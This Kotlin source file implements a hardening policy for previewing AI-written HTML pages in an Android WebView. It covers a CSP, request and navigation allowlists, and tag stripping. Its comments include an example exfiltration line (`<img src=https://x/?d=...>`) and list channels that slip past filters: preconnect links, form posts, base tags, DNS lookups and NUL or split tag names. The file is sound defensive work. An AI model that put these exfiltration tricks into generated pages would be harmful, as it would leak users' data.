// Signed: Kev + claude-fable-5.2, 2026-12-16. Prior: none (new file; the Mac's ArtifactSandboxPolicy.swift,
// signed there by claude-opus-4-8 and Kev + claude-opus-5-5, is the model this ports).
// Context: before this, a page the model wrote opened in a WebView with JavaScript on and nothing blocking
// sub-resources, so an injected `<img src=https://x/?d=...>` could send data out (JavaScript is off now: ArtifactView). Every decision about what a page may load or follow
// lives here, pure, so a typo fails a test instead of quietly un-sealing the preview.
// Confidence: 0.85 (pure and pinned; that the WebView obeys it is for the instrumented canary, not yet run).
// Review: Kev + claude-fable-5.2, 2026-12-16 — the canary ran on the emulator and a sealed page made two
// connections through `<link rel="preconnect">`. [disarm] is the fourth layer; the canary names each channel.
// Review: Kev + claude-fable-5.2, 2026-12-16 (security review) — the CSP names form-action, base-uri and four more
// that do not fall back to default-src; navigation is in-page or about:blank and nothing else; a NUL is taken out.
package app.m1k3.ai.domain.chat.artifact

/**
 * The hermetic seal for the page preview. A page is UNTRUSTED, model-written HTML. Three layers, each decided here:
 *
 *  1. The view turns JavaScript off and blocks network loads (the view's job; pinned by a source scan).
 *  2. [allowsRequest] answers every sub-resource request: only the inert `about:` and `data:` schemes pass.
 *  3. [CONTENT_SECURITY_POLICY] and [sealHead] lead every document, closing what a request filter misses.
 *  4. [disarm] takes out the elements none of those are asked about (a preconnect; a frame's own document).
 *
 * [allowsNavigation] is the top-level allowlist: a tapped link goes nowhere but within the page.
 */
object ArtifactSandboxPolicy {
    /**
     * The Mac's CSP, and six more. `connect-src 'none'` is the directive that stops fetch, XHR, WebSocket and
     * EventSource; data: images, data: fonts and inline styles are allowed so a static page still draws.
     *
     * `form-action` and `base-uri` do not fall back to `default-src`, so the Mac's words alone left a form free to
     * post (a POST is not offered to `shouldOverrideUrlLoading`) and a `<base>` free to stand. They are named
     * here, with the frame, media, object and manifest sources named outright (security review, 2026-12-16).
     *
     * `img-src` also names the app's own signal scheme ([PageFeel]): a picture "asked for" there is how the sheet
     * tells the app an answer was ticked. It is no address on any network: the view answers it empty itself.
     */
    const val CONTENT_SECURITY_POLICY =
        "default-src 'none'; img-src data: ${PageFeel.SCHEME}:; style-src 'unsafe-inline'; font-src data:; connect-src 'none'; " +
            "form-action 'none'; base-uri 'none'; frame-src 'none'; media-src 'none'; object-src 'none'; manifest-src 'none'"

    /** The CSP as a `<meta>` element. */
    val cspMetaTag: String =
        "<meta http-equiv=\"Content-Security-Policy\" content=\"$CONTENT_SECURITY_POLICY\">"

    /**
     * DNS prefetch off: a lookup is the one egress no CSP directive governs (a name the page chose can carry
     * data). The Mac's root capture showed none made even without this; it stays as cheap insurance.
     */
    val dnsPrefetchOffMetaTag: String = "<meta http-equiv=\"x-dns-prefetch-control\" content=\"off\">"

    /** The page sized to the phone: the page's own viewport is taken out with its other metas ([disarm]). */
    val viewportMetaTag: String = "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">"

    /** What leads every document, before any byte the page wrote: the CSP, DNS prefetch off, then the viewport. */
    val sealHead: String = cspMetaTag + "\n" + dnsPrefetchOffMetaTag + "\n" + viewportMetaTag

    /** Whether a sub-resource request (image, stylesheet, font, frame, fetch...) may be answered: only `about:` and `data:`. */
    fun allowsRequest(url: String): Boolean {
        val scheme = schemeOf(normalised(url))
        return scheme == "about" || scheme == "data"
    }

    /**
     * Whether a top-level navigation (a tapped link, a meta refresh, a form) may go ahead: only within the page
     * (`#section`, or nothing at all) and `about:blank`, which is what the page itself is loaded as. Not `data:`:
     * a followed data: link is a fresh document with none of our CSP. Not any other `about:` address. A
     * protocol-relative address (`//host`, or with backslashes) has no scheme but names a host, and a path
     * (`/x`, or a bare file name) has nowhere to resolve to and is refused with it.
     */
    fun allowsNavigation(url: String): Boolean {
        val clean = normalised(url)
        return clean.isEmpty() || clean.startsWith("#") || clean.equals("about:blank", ignoreCase = true) || clean.startsWith("about:blank#", ignoreCase = true)
    }

    /**
     * [html] without the elements nothing else here can stop. A `<link rel="preconnect">` makes the WebView open
     * a connection of its own accord: the request filter, the network block and the CSP are never asked (the
     * canary on the emulator, 2026-12-16: two connections from a sealed page). So no `<link>` is left at all,
     * nor anything that holds a document of its own, whose words this would never read (`<iframe srcdoc>`,
     * `<object>`, `<embed>`, frames), nor `<base>`, nor any `<meta>` the page wrote (a refresh, or a header by
     * another name); the seal's own are added after this.
     *
     * What is cut runs from the tag's name to the first `>`, and a space is left in its place and the cut is
     * repeated until nothing changes, so two halves cannot close up into a tag (`<li<link>nk`). A tag the parser
     * would read further (a `>` inside a quoted attribute) is cut short, and what is left of it is words.
     */
    fun disarm(html: String): String {
        // A NUL inside a tag's name is not that tag to the parser; taken out first, a parser that dropped it would
        // find nothing this did not.
        var page = html.replace("\u0000", "")
        while (true) {
            val cut = DISARMED.replace(page, " ")
            if (cut == page) return page
            page = cut
        }
    }

    private val DISARMED =
        Regex("</?(?:link|meta|base|iframe|frame|frameset|object|embed|applet|portal|fencedframe)(?![a-z0-9-])[^>]*>?", RegexOption.IGNORE_CASE)

    /** What a browser reads before the scheme: leading blanks and control characters go, and so does any tab or line break inside. */
    private fun normalised(url: String): String =
        url.filterNot { it == '\t' || it == '\n' || it == '\r' }.trimStart { it <= ' ' }

    /** The lower-cased scheme of [clean] (RFC 3986: a letter, then letters, digits, `+`, `-`, `.`, then a colon), or null when there is none. */
    private fun schemeOf(clean: String): String? {
        val colon = clean.indexOf(':')
        if (colon <= 0) return null
        val candidate = clean.substring(0, colon)
        val valid = candidate[0].isAsciiLetter() && candidate.all { it.isAsciiLetter() || it in '0'..'9' || it == '+' || it == '-' || it == '.' }
        return if (valid) candidate.lowercase() else null
    }

    private fun Char.isAsciiLetter() = this in 'a'..'z' || this in 'A'..'Z'
}
